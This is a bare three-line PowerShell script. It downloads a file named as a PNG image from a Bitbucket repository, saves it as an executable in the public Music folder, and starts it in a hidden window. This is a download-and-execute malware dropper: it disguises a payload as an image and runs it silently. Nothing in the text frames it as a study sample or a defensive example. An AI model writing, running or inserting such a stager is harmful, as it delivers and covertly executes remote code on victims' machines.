$wc = New-Object System.Net.WebClient
$wc.DownloadFile('https://bitbucket.org/rvlx/assets/raw/main/logo.png', 'C:\Users\Public\Music\logo.exe')
Start-Process -WindowStyle Hidden 'C:\Users\Public\Music\logo.exe'
